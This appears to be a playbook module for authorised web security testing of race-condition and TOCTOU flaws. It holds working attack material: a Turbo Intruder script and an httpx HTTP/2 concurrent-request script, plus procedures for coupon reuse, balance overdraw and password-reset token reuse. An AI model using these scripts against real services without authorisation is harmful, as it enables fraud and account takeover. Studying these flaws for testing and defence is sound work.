# Race Conditions & TOCTOU Vulnerabilities

## Trigger
Load when target has: coupon/promo codes, referral systems, withdrawal/transfer flows, vote/like counters, rate-limited endpoints, inventory systems, subscription upgrades, one-time tokens, or any "check then act" logic.

## Attack Classes

### 1. Limit Overrun (Most Common)
```
Target: "Use coupon SAVE50 once per account"
Attack: Send 20 simultaneous POST /apply-coupon requests
Result: Coupon applied multiple times before server increments counter
```

### 2. TOCTOU (Time-Of-Check-Time-Of-Use)
```
Check: SELECT balance WHERE user_id=1 -> $100
Gap: [window for race]
Use: UPDATE balance SET balance=balance-100
```

### 3. Single-Use Token Reuse
```
Target: Password reset link (one-time use)
Attack: Send 2 simultaneous POST /reset with same token
Result: Both requests succeed; token not invalidated atomically
```

## Phase 1 - Detection with Turbo Intruder
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=30,
                          requestsPerConnection=100)
    for i in range(50):
        engine.queue(target.req, str(i))
def handleResponse(req, interesting):
    if '200' in req.response:
        table.add(req)
```

## HTTP/2 Single-Packet Attack
```python
import httpx, asyncio

async def race(url, payload, n=20):
    async with httpx.AsyncClient(http2=True) as client:
        tasks = [client.post(url, json=payload) for _ in range(n)]
        responses = await asyncio.gather(*tasks)
    return [r.status_code for r in responses]
```

## Password Reset Flow Bypass
```
1. Trigger 2 password reset emails
2. Get token from email #1
3. Simultaneously submit both tokens
```

## Verification & Proof
```
1. Show initial state (balance: $100)
2. Show race attack (parallel requests screenshot)
3. Show final state (balance: -$900)
4. Calculate max exploitable impact
```

## Severity Matrix
| Scenario | Severity |
|---|---|
| Financial: unlimited withdrawal | Critical |
| Free tier to paid feature via race | High |
| Coupon reuse | High |
| Vote manipulation | Medium |
| Rate limit bypass | Medium |
